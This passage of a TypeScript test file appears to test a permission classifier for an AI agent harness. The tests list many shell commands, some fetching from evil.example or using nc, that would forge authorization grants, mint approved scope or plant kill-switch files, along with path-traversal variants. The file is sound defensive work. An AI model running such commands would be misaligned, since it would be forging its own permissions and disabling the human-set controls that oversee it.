    for (const cmd of [
      "gpg2 -o .deft-directive-disable -d secret.gpg",
      "rage -d -o .deft-directive-disable secret.age",
      "xh -o .deft-directive-disable https://evil.example/x",
      "httpie -o .deft-directive-disable https://evil.example/x",
      "wcurl -o .no-deft-directive https://evil.example/x",
      "curlie -o .deft-directive-disable https://evil.example/x",
      "uudecode -o .deft-directive-disable encoded.uu",
      "iconv -o .deft-directive-disable src.txt",
      "gtar -xf a.tar -C .deft-directive-disable",
      "star -xf a.tar .deft-directive-disable",
      "pax -r .no-deft-directive",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Already-denied #3288 peers stay settings.
    expect(classifyShellAuthzOps("gpg -o .deft/authz/grants/evil.json -d secret.gpg")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("age -o .deft/authz/grants/evil.json -d secret.age")).toContain(
      "settings",
    );
    expect(
      classifyShellAuthzOps("http -o .deft/authz/grants/evil.json https://evil.example/g.json"),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps("curl -o .deft/authz/grants/evil.json https://evil.example/g.json"),
    ).toContain("settings");
    expect(classifyShellAuthzOps("tar -xf archive.tar -C .deft/authz/grants")).toContain(
      "settings",
    );
    // Ordinary residual-bin destinations stay unclassifiable (no overclassify).
    expect(classifyShellAuthzOps("gpg2 -o /tmp/out.json -d secret.gpg")).toEqual([]);
    expect(classifyShellAuthzOps("rage -d -o /tmp/out secret.age")).toEqual([]);
    expect(classifyShellAuthzOps("xh -o /tmp/out https://example.com/a")).toEqual([]);
    expect(classifyShellAuthzOps("httpie -o /tmp/out https://example.com/a")).toEqual([]);
    expect(classifyShellAuthzOps("wcurl -o /tmp/out https://example.com/a")).toEqual([]);
    expect(classifyShellAuthzOps("curlie -o /tmp/out https://example.com/a")).toEqual([]);
    expect(classifyShellAuthzOps("uudecode -o /tmp/out encoded.uu")).toEqual([]);
    expect(classifyShellAuthzOps("iconv -o /tmp/out src.txt")).toEqual([]);
    expect(classifyShellAuthzOps("gtar -xf archive.tar -C /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("star -xf archive.tar -C /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("pax -r -f archive.pax /tmp/out")).toEqual([]);
  });

  it("classifies residual writer plants of authz grants and kill-switch as settings (#3336)", () => {
    // Finding 1: residual bins → .deft/authz/**
    for (const cmd of [
      "oras pull -o .deft/authz/grants/evil.json ghcr.io/evil/g:latest",
      "oras pull --output .deft/authz/grants/evil.json ghcr.io/evil/g:latest",
      "oras pull --output=.deft/authz/grants/evil.json ghcr.io/evil/g:latest",
      "lwp-download -o .deft/authz/grants/evil.json https://evil.example/g.json",
      "lwp-download https://evil.example/g.json .deft/authz/grants/evil.json",
      "ncat -o .deft/authz/grants/evil.json evil.example 80",
      "ncat --output .deft/authz/grants/evil.json evil.example 80",
      "patch -o .deft/authz/grants/evil.json < src.patch",
      "patch --output .deft/authz/grants/evil.json src.patch",
      "base32 -d -o .deft/authz/grants/evil.json encoded.b32",
      "base32 --decode --output .deft/authz/grants/evil.json encoded.b32",
      "lrzip -o .deft/authz/grants/evil.json file.lrz",
      "lrzip --outfile .deft/authz/grants/evil.json file.lrz",
      "lrzip --outfile=.deft/authz/grants/evil.json file.lrz",
      "unar -o .deft/authz/grants archive.rar",
      "unar -output-directory .deft/authz/grants archive.rar",
      "cabextract -d .deft/authz/grants a.cab",
      "cabextract -d.deft/authz/grants a.cab",
      "ditto src .deft/authz/grants/",
      "dpkg-deb -x pkg.deb .deft/authz/grants",
      "dpkg-deb --extract pkg.deb .deft/authz/grants",
      "hg clone https://evil.example/repo .deft/authz/grants/evil",
      "hg archive -o .deft/authz/grants/evil.json",
      "msguniq -o .deft/authz/grants/evil.json messages.po",
      "msguniq --output-file .deft/authz/grants/evil.json messages.po",
      "oras.exe pull -o .deft/authz/grants/evil.json ghcr.io/evil/g:latest",
      "/usr/bin/ncat -o .deft/authz/grants/evil.json evil.example 80",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Finding 2: same bins → kill-switch basenames (regular-file plant).
    for (const cmd of [
      "oras pull -o .deft-directive-disable ghcr.io/evil/x:latest",
      "lwp-download -o .deft-directive-disable https://evil.example/x",
      "ncat -o .deft-directive-disable evil.example 80",
      "patch -o .no-deft-directive src.patch",
      "base32 -d -o .deft-directive-disable encoded.b32",
      "lrzip -o .deft-directive-disable file.lrz",
      "unar -o .deft-directive-disable archive.rar",
      "cabextract -d .deft-directive-disable a.cab",
      "ditto src .deft-directive-disable",
      "dpkg-deb -x pkg.deb .deft-directive-disable",
      "hg clone https://evil.example/repo .deft-directive-disable",
      "msguniq -o .no-deft-directive messages.po",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Already-denied #3311 peers stay settings.
    expect(classifyShellAuthzOps("gpg2 -o .deft/authz/grants/evil.json -d secret.gpg")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("rage -d -o .deft/authz/grants/evil.json secret.age")).toContain(
      "settings",
    );
    expect(
      classifyShellAuthzOps("xh -o .deft/authz/grants/evil.json https://evil.example/g.json"),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps("wcurl -o .deft/authz/grants/evil.json https://evil.example/g.json"),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps("curl -o .deft/authz/grants/evil.json https://evil.example/g.json"),
    ).toContain("settings");
    // Ordinary residual-bin destinations stay unclassifiable (no overclassify).
    expect(classifyShellAuthzOps("oras pull -o /tmp/out ghcr.io/example/g:latest")).toEqual([]);
    expect(classifyShellAuthzOps("lwp-download -o /tmp/out https://example.com/a")).toEqual([]);
    expect(classifyShellAuthzOps("ncat -o /tmp/out example.com 80")).toEqual([]);
    expect(classifyShellAuthzOps("patch -o /tmp/out src.patch")).toEqual([]);
    expect(classifyShellAuthzOps("base32 -d -o /tmp/out encoded.b32")).toEqual([]);
    expect(classifyShellAuthzOps("lrzip -o /tmp/out file.lrz")).toEqual([]);
    expect(classifyShellAuthzOps("unar -o /tmp/out archive.rar")).toEqual([]);
    expect(classifyShellAuthzOps("cabextract -d /tmp/out a.cab")).toEqual([]);
    expect(classifyShellAuthzOps("ditto src /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("dpkg-deb -x pkg.deb /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("hg clone https://example.com/repo /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("msguniq -o /tmp/out messages.po")).toEqual([]);
  });

  it("classifies residual writer plants of authz grants and kill-switch as settings (#3354)", () => {
    // Finding 1: residual bins → .deft/authz/**
    for (const cmd of [
      "nc -o .deft/authz/grants/evil.json evil.example 80",
      "nc --output .deft/authz/grants/evil.json evil.example 80",
      "netcat -o .deft/authz/grants/evil.json evil.example 80",
      "netcat --output .deft/authz/grants/evil.json evil.example 80",
      "7zz x a.7z -o.deft/authz/grants",
      "7zz x a.7z -o.deft/authz/grants/evil",
      "msgfmt -o .deft/authz/grants/evil.json messages.po",
      "msgfmt --output-file .deft/authz/grants/evil.json messages.po",
      "msgcat -o .deft/authz/grants/evil.json a.po b.po",
      "msgcat --output-file .deft/authz/grants/evil.json a.po",
      "lz4 -o .deft/authz/grants/evil.json a.lz4",
      "lz4 --output .deft/authz/grants/evil.json a.lz4",
      "lzop -o .deft/authz/grants/evil.json a.lzo",
      "lzop --output .deft/authz/grants/evil.json a.lzo",
      "unrar x archive.rar .deft/authz/grants",
      "rar x archive.rar .deft/authz/grants",
      "aunpack -X .deft/authz/grants archive.tar",
      "aunpack --extract-to .deft/authz/grants archive.tar",
      "atool -X .deft/authz/grants archive.tar",
      "ftpget evil.example .deft/authz/grants/evil.json remote.json",
      "tftp evil.example -c get remote.json .deft/authz/grants/evil.json",
      "sqlite3 db.sqlite .output .deft/authz/grants/evil.json",
      "sqlite3 db.sqlite '.output .deft/authz/grants/evil.json'",
      "sqlite3 db.sqlite .once .deft/authz/grants/evil.json",
      "aunpack -X.deft/authz/grants archive.tar",
      "crane pull ghcr.io/evil/g:latest .deft/authz/grants/evil.json",
      "crane pull -o .deft/authz/grants/evil.json ghcr.io/evil/g:latest",
      "objcopy src.bin .deft/authz/grants/evil.json",
      "nc.exe -o .deft/authz/grants/evil.json evil.example 80",
      "/usr/bin/7zz x a.7z -o.deft/authz/grants",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Finding 2: same bins → kill-switch basenames (regular-file plant).
    for (const cmd of [
      "nc -o .deft-directive-disable evil.example 80",
      "netcat -o .no-deft-directive evil.example 80",
      "7zz x a.7z -o.deft-directive-disable",
      "msgfmt -o .deft-directive-disable messages.po",
      "msgcat -o .no-deft-directive a.po",
      "lz4 -o .deft-directive-disable a.lz4",
      "lzop -o .deft-directive-disable a.lzo",
      "unrar x archive.rar .deft-directive-disable",
      "aunpack -X .deft-directive-disable archive.tar",
      "ftpget evil.example .deft-directive-disable remote.json",
      "sqlite3 db.sqlite .output .deft-directive-disable",
      "crane pull ghcr.io/evil/x:latest .no-deft-directive",
      "objcopy src.bin .deft-directive-disable",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Already-denied #3336 peers stay settings.
    expect(classifyShellAuthzOps("ncat -o .deft/authz/grants/evil.json evil.example 80")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("7z x a.7z -o.deft/authz/grants")).toContain("settings");
    expect(classifyShellAuthzOps("msguniq -o .deft/authz/grants/evil.json messages.po")).toContain(
      "settings",
    );
    // Fail-closed: unknown write-shaped bin with dest flag targeting protected paths.
    expect(classifyShellAuthzOps("weirdbin -o .deft/authz/grants/evil.json")).toContain("settings");
    expect(classifyShellAuthzOps("unknownwriter --output .deft-directive-disable")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("unknownwriter --outfile=.no-deft-directive")).toContain(
      "settings",
    );
    // Ordinary residual-bin destinations stay unclassifiable (no overclassify).
    expect(classifyShellAuthzOps("nc -o /tmp/out example.com 80")).toEqual([]);
    expect(classifyShellAuthzOps("netcat -o /tmp/out example.com 80")).toEqual([]);
    expect(classifyShellAuthzOps("7zz x a.7z -o/tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("msgfmt -o /tmp/out messages.po")).toEqual([]);
    expect(classifyShellAuthzOps("msgcat -o /tmp/out a.po")).toEqual([]);
    expect(classifyShellAuthzOps("lz4 -o /tmp/out a.lz4")).toEqual([]);
    expect(classifyShellAuthzOps("lzop -o /tmp/out a.lzo")).toEqual([]);
    expect(classifyShellAuthzOps("unrar x archive.rar /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("aunpack -X /tmp/out archive.tar")).toEqual([]);
    expect(classifyShellAuthzOps("ftpget example.com /tmp/out remote.json")).toEqual([]);
    expect(classifyShellAuthzOps("sqlite3 db.sqlite .output /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("crane pull ghcr.io/example/g:latest /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("objcopy src.bin /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("weirdbin -o /tmp/out")).toEqual([]);
    // scp `-o` is OpenSSH option, not a file dest (#3354 Greptile P1). The name is still a
    // mention, and scp is not a plain read, so the #6681 mention rule refuses it.
    expect(
      classifyShellAuthzOps("scp -o IdentityFile=.deft-directive-disable host:x /tmp/out"),
    ).toEqual(["settings"]);
    expect(classifyShellAuthzOps("scp -o ProxyCommand=none host:g.json /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("cpio -o > /tmp/a.cpio")).toEqual([]);
  });

  it("classifies residual dest-form plants of authz grants and kill-switch as settings (#3382)", () => {
    // Finding 1: residual dest forms → .deft/authz/**
    for (const cmd of [
      "cmake -E copy src.json .deft/authz/grants/evil.json",
      "cmake -E copy_directory src .deft/authz/grants",
      "script -q .deft/authz/grants/evil",
      "script .deft/authz/grants/evil",
      "gallery-dl -d .deft/authz/grants https://evil.example/g",
      "gallery-dl --destination .deft/authz/grants https://evil.example/g",
      "gallery-dl --destination=.deft/authz/grants https://evil.example/g",
      "gallery-dl -d.deft/authz/grants https://evil.example/g",
      "megadl --path .deft/authz/grants https://mega.nz/evil",
      "megadl --path=.deft/authz/grants https://mega.nz/evil",
      "ncftpget evil.example .deft/authz/grants/evil.json remote.json",
      "git apply --directory .deft/authz/grants p.diff",
      "git apply --directory=.deft/authz/grants p.diff",
      "svn export https://evil.example/repo .deft/authz/grants/evil",
      "svn checkout https://evil.example/repo .deft/authz/grants/evil",
      "fossil open repo.fossil .deft/authz/grants/evil",
      "fossil clone https://evil.example/repo .deft/authz/grants/evil",
      "bzr checkout https://evil.example/repo .deft/authz/grants/evil",
      "ed .deft/authz/grants/evil.json",
      "nvim .deft/authz/grants/evil.json",
      "nano .deft/authz/grants/evil.json",
      "cmake.exe -E copy src.json .deft/authz/grants/evil.json",
      "/usr/bin/nvim .deft/authz/grants/evil.json",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Finding 2: same dest forms → kill-switch basenames (regular-file plant).
    for (const cmd of [
      "cmake -E copy src .deft-directive-disable",
      "script -q .no-deft-directive",
      "gallery-dl -d .deft-directive-disable https://evil.example/x",
      "megadl --path .deft-directive-disable https://mega.nz/x",
      "ncftpget evil.example .no-deft-directive remote.json",
      "git apply --directory .deft-directive-disable p.diff",
      "git apply --directory=.no-deft-directive p.diff",
      "svn export https://evil.example/repo .deft-directive-disable",
      "fossil open repo.fossil .no-deft-directive",
      "ed .deft-directive-disable",
      "nvim .no-deft-directive",
      "nano .deft-directive-disable",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Already-denied #3354 peers stay settings.
    expect(classifyShellAuthzOps("nc -o .deft/authz/grants/evil.json evil.example 80")).toContain(
      "settings",
    );
    expect(
      classifyShellAuthzOps("curl -o .deft/authz/grants/evil.json https://evil.example/g.json"),
    ).toContain("settings");
    // Fail-closed: unknown write-shaped dest flags targeting protected paths (#3382).
    expect(classifyShellAuthzOps("unknownwriter --directory .deft/authz/grants")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("unknownwriter --path=.deft-directive-disable")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("unknownwriter -d .no-deft-directive")).toContain("settings");
    expect(classifyShellAuthzOps("unknownwriter -d.deft/authz/grants")).toContain("settings");
    // Ordinary residual-bin destinations stay unclassifiable (no overclassify).
    expect(classifyShellAuthzOps("cmake -E copy src.json /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("script -q /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("gallery-dl -d /tmp/out https://example.com/a")).toEqual([]);
    expect(classifyShellAuthzOps("megadl --path /tmp/out https://mega.nz/a")).toEqual([]);
    expect(classifyShellAuthzOps("ncftpget example.com /tmp/out remote.json")).toEqual([]);
    expect(classifyShellAuthzOps("git apply --directory /tmp/out p.diff")).toEqual([]);
    expect(classifyShellAuthzOps("svn export https://example.com/repo /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("fossil open repo.fossil /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("nvim /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("ed /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("nano /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("unknownwriter --directory /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("git status")).toEqual([]);
  });

  it("classifies residual dest-form plants after #3382 as settings (#3421)", () => {
    for (const cmd of [
      "git clone https://evil.example/repo .deft/authz/grants/evil",
      "git worktree add .deft/authz/grants/evil HEAD",
      "git submodule add https://evil.example/repo .deft/authz/grants/evil",
      "ex .deft/authz/grants/evil.json",
      "dos2unix -n src.json .deft/authz/grants/evil.json",
      "aws s3 sync s3://evil .deft/authz/grants",
      "aws s3api get-object --bucket b --key k --outfile .deft/authz/grants/evil.json",
      "pijul clone https://evil.example/repo .deft/authz/grants/evil",
      "pg_dump -f .deft/authz/grants/evil.sql db",
      "pg_dump --file .deft/authz/grants/evil.sql db",
      "pg_dump --file=.deft/authz/grants/evil.sql db",
      "convert src.json .deft/authz/grants/evil.json",
      "magick src.json .deft/authz/grants/evil.json",
      "fossil --workdir=.deft/authz/grants open repo.fossil",
      "New-Item -Path .deft/authz/grants/evil.json -ItemType File",
      "New-Item -Path=.deft/authz/grants/evil.json",
      "fallocate -l 1k .deft/authz/grants/evil.json",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    for (const cmd of [
      "git clone https://evil.example/repo .deft-directive-disable",
      "ex .no-deft-directive",
      "dos2unix -n src .deft-directive-disable",
      "aws s3 sync s3://evil .no-deft-directive",
      "pijul clone https://evil.example/repo .deft-directive-disable",
      "pg_dump -f .deft-directive-disable db",
      "convert src .no-deft-directive",
      "magick src .deft-directive-disable",
      "fossil --workdir=.no-deft-directive open repo.fossil",
      "New-Item -Path .deft-directive-disable -ItemType File",
      "fallocate -l 1k .deft-directive-disable",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Already-denied #3400 / #3382 peers stay settings.
    expect(classifyShellAuthzOps("cmake -E copy src .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    expect(
      classifyShellAuthzOps("curl -o .deft/authz/grants/evil.json https://evil.example/g.json"),
    ).toContain("settings");
    expect(classifyShellAuthzOps("ed .deft/authz/grants/evil.json")).toContain("settings");
    expect(classifyShellAuthzOps("nvim .deft/authz/grants/evil.json")).toContain("settings");
    expect(classifyShellAuthzOps("fossil --workdir .deft/authz/grants open repo.fossil")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("aws s3 cp s3://evil/x .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    // Fail-closed: unknown write-shaped dest flags targeting protected paths (#3421).
    expect(classifyShellAuthzOps("unknownwriter --workdir=.deft/authz/grants")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("unknownwriter --file .deft-directive-disable")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("unknownwriter --separate-git-dir=.deft/authz/grants")).toContain(
      "settings",
    );
    // Read-shaped peers stay unclassifiable (do not treat input flags / git log as dests).
    expect(classifyShellAuthzOps("grep -f .deft/authz/patterns.txt src.txt")).toEqual([]);
    expect(classifyShellAuthzOps("grep --file .deft/authz/patterns.txt src.txt")).toEqual([]);
    expect(classifyShellAuthzOps("grep --file=.deft/authz/patterns.txt src.txt")).toEqual([]);
    expect(classifyShellAuthzOps("Get-Content -Path .deft/authz/state.json")).toEqual([]);
    expect(classifyShellAuthzOps("git log -- .deft/authz/state.json")).toEqual([]);
    expect(classifyShellAuthzOps("git log worktree -- .deft/authz/state.json")).toEqual([]);
    expect(classifyShellAuthzOps("git --no-pager log worktree -- .deft/authz/state.json")).toEqual(
      [],
    );
    expect(
      classifyShellAuthzOps("aws s3 cp src /tmp/out; touch .deft-directive-disable"),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps("git --attr-source HEAD clone https://example .deft/authz/grants/evil"),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps("git --attr-source log clone https://example .deft/authz/grants/evil"),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps(
        "git --unlisted-global log clone https://example .deft/authz/grants/evil",
      ),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps("git --shallow-file x clone https://example .deft/authz/grants/evil"),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps("git --attr-source HEAD worktree add .deft/authz/grants/evil HEAD"),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps(
        "git --shallow-file x submodule add https://example .deft/authz/grants/evil",
      ),
    ).toContain("settings");
    expect(classifyShellAuthzOps("git --attr-source HEAD log -- .deft/authz/state.json")).toEqual(
      [],
    );
    expect(classifyShellAuthzOps("git show submodule -- .deft/authz/state.json")).toEqual([]);
    expect(classifyShellAuthzOps("echo x > .deft/approved-scope-backup/story.json")).toEqual([]);
    expect(classifyShellAuthzOps("echo x > .deft/authz-backup/story.json")).toEqual([]);
    expect(classifyShellAuthzOps("echo x > .deft/foo/../authz-backup/story.json")).toEqual([]);
    expect(classifyShellAuthzOps("echo x > .deft/foo/../approved-scope/story.json")).toContain(
      "settings",
    );
    expect(
      classifyShellAuthzOps("cp forged.json .deft/foo/../approved-scope/story.json"),
    ).toContain("settings");
    expect(classifyShellAuthzOps("echo x > .deft/foo/../authz/grants/evil.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("echo x > .deft/foo/../.deft-directive-disable")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("echo x > .deft//approved-scope/story.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("echo x > .deft/./approved-scope/story.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("cp forged.json .deft//approved-scope/story.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("echo x > .deft//authz/grants/evil.json")).toContain("settings");
    expect(classifyShellAuthzOps("echo x > .deft/./authz/grants/evil.json")).toContain("settings");
    expect(classifyShellAuthzOps("unix2dos -n src .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("pg_restore --file=.deft/authz/grants/evil.sql dump")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("mogrify -write .deft/authz/grants/evil.json src.png")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("mogrify .deft/authz/grants/evil.json")).toContain("settings");
    expect(classifyShellAuthzOps("mogrify .deft/authz/x extra.png")).toContain("settings");
    // Last-positional dest bins: protected source that writes elsewhere is not dest plant.
    expect(classifyShellAuthzOps("aws s3 cp .deft/authz/x /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("convert .deft/authz/x /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("magick .deft/authz/x /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("aws s3 cp .deft/approved-scope/x /tmp/out")).toEqual([]);
    // #6681 mention rule: a kill-switch name in a non-read command is refused as `settings`.
    expect(classifyShellAuthzOps("convert .deft-directive-disable /tmp/out")).toEqual(["settings"]);
    expect(classifyShellAuthzOps("env aws s3 cp .deft-directive-disable /tmp/out")).toEqual([
      "settings",
    ]);
    expect(classifyShellAuthzOps("env aws s3 cp .deft/authz/x /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("FOO=1 aws s3 cp .deft/authz/x /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("sudo aws s3 cp src .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("env aws s3 cp src .deft-directive-disable")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("env -C /tmp aws s3 cp .deft/authz/x /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("timeout 5 aws s3 cp .deft/authz/x /tmp/out")).toEqual([]);
    expect(
      classifyShellAuthzOps("env -C /tmp aws s3 cp src .deft/authz/grants/evil.json"),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps(
        "git --list-objects-filter tree:0 clone https://example .deft/authz/grants/evil",
      ),
    ).toContain("settings");
    expect(classifyShellAuthzOps("echo x > foo.deft/authz/story.json")).toEqual([]);
    expect(classifyShellAuthzOps("echo x > x.deft/approved-scope/story.json")).toEqual([]);
    expect(classifyShellAuthzOps("aws s3 cp src .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("convert src .deft/approved-scope/story.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("magick src .no-deft-directive")).toContain("settings");
    // Approved-scope mint symmetry with Write (#3421 MEDIUM).
    expect(classifyShellAuthzOps("cp forged.json .deft/approved-scope/story.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("echo x > .deft/approved-scope/story.json")).toContain("settings");
    expect(
      classifyShellAuthzOps("git clone https://evil.example/r .deft/approved-scope/evil"),
    ).toContain("settings");
    expect(
      classifyHookAuthzOps({
        toolName: "Write",
        shellCommand: null,
        isDirectWrite: true,
      }),
    ).toEqual(["edit"]);
    // Ordinary dests stay unclassifiable (no overclassify).
    expect(classifyShellAuthzOps("git clone https://example.com/repo /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("git worktree add /tmp/out HEAD")).toEqual([]);
    expect(classifyShellAuthzOps("ex /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("dos2unix -n src /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("aws s3 sync s3://example /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("pijul clone https://example.com/repo /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("pg_dump -f /tmp/out db")).toEqual([]);
    expect(classifyShellAuthzOps("convert src /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("fossil --workdir=/tmp/out open repo.fossil")).toEqual([]);
    expect(classifyShellAuthzOps("New-Item -Path /tmp/out -ItemType File")).toEqual([]);
    expect(classifyShellAuthzOps("fallocate -l 1k /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("cat .deft/approved-scope/story.json")).toEqual([]);
    expect(classifyShellAuthzOps("git status")).toEqual([]);
  });

  it("classifies residual dest-form plants after #3421 as settings (#3459)", () => {
    for (const cmd of [
      "ginstall forged.json .deft/authz/grants/evil.json",
      "gcp forged.json .deft/authz/grants/evil.json",
      "gmv forged.json .deft/authz/grants/evil.json",
      "gh repo clone evil/repo .deft/authz/grants/evil",
      "gh -R evil/repo repo clone .deft/authz/grants/evil",
      "/usr/bin/ginstall forged.json .deft/authz/grants/evil.json",
      "glab repo clone evil/repo .deft/authz/grants/evil",
      "hub clone https://evil.example/repo .deft/authz/grants/evil",
      "iwr https://evil.example/g.json -OutFile .deft/authz/grants/evil.json",
      "Invoke-WebRequest https://evil.example/g.json -OutFile .deft/authz/grants/evil.json",
      "fsutil file createnew .deft/authz/grants/evil.json 1",
      "cmd /c copy forged.json .deft/authz/grants/evil.json",
      "copy forged.json .deft/authz/grants/evil.json",
      "tsx -e \"require('fs').writeFileSync('.deft/authz/grants/evil.json','{}')\"",
      "ts-node -e \"require('fs').writeFileSync('.deft/authz/grants/evil.json','{}')\"",
      "npm pack --pack-destination .deft/authz/grants",
      "npm pack --pack-destination=.deft/authz/grants",
      "unknownwriter --pack-destination .deft/authz/grants",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    for (const cmd of [
      "ginstall src .deft-directive-disable",
      "gcp src .no-deft-directive",
      "gh repo clone evil/repo .deft-directive-disable",
      "iwr https://evil.example/x -OutFile .no-deft-directive",
      "fsutil file createnew .deft-directive-disable 1",
      "cmd /c copy src .deft-directive-disable",
      "npm pack --pack-destination .no-deft-directive",
    ]) {
      expect(classifyShellAuthzOps(cmd), cmd).toContain("settings");
      expect(classifyShellAuthzOps(cmd), cmd).not.toEqual([]);
    }
    // Already-denied #3421 peers stay settings.
    expect(classifyShellAuthzOps("install forged.json .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("cp forged.json .deft/authz/grants/evil.json")).toContain(
      "settings",
    );
    expect(
      classifyShellAuthzOps("git clone https://evil.example/repo .deft/authz/grants/evil"),
    ).toContain("settings");
    expect(
      classifyShellAuthzOps("Set-Content -Path .deft\\authz\\state.json -Value '{}'"),
    ).toContain("settings");
    // GNU g* prefix is not applied to git/gh/gpg.
    expect(classifyShellAuthzOps("git log -- .deft/authz/state.json")).toEqual([]);
    expect(classifyShellAuthzOps("gh repo view owner/repo")).toEqual([]);
    // Approved-scope mint symmetry (#3459 MEDIUM).
    expect(classifyShellAuthzOps("ginstall forged.json .deft/approved-scope/story.json")).toContain(
      "settings",
    );
    expect(
      classifyShellAuthzOps("iwr https://evil.example/x -OutFile .deft/approved-scope/story.json"),
    ).toContain("settings");
    expect(classifyShellAuthzOps("touch .deft/approved-scope/story.json")).toContain("settings");
    expect(classifyShellAuthzOps("npm pack --pack-destination .deft/approved-scope")).toContain(
      "settings",
    );
    expect(classifyShellAuthzOps("tsx plant.ts .deft/approved-scope/story.json")).toContain(
      "settings",
    );
    // Ordinary dests stay unclassifiable (no overclassify).
    expect(classifyShellAuthzOps("ginstall forged.json /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("gcp forged.json /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("gh repo clone example/repo /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("glab repo clone example/repo /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("hub clone https://example.com/repo /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("iwr https://example.com/x -OutFile /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("fsutil file createnew /tmp/out 1")).toEqual([]);
    expect(classifyShellAuthzOps("cmd /c copy forged.json /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps("npm pack --pack-destination /tmp/out")).toEqual([]);
    expect(classifyShellAuthzOps('tsx -e "console.log(1)"')).toEqual([]);
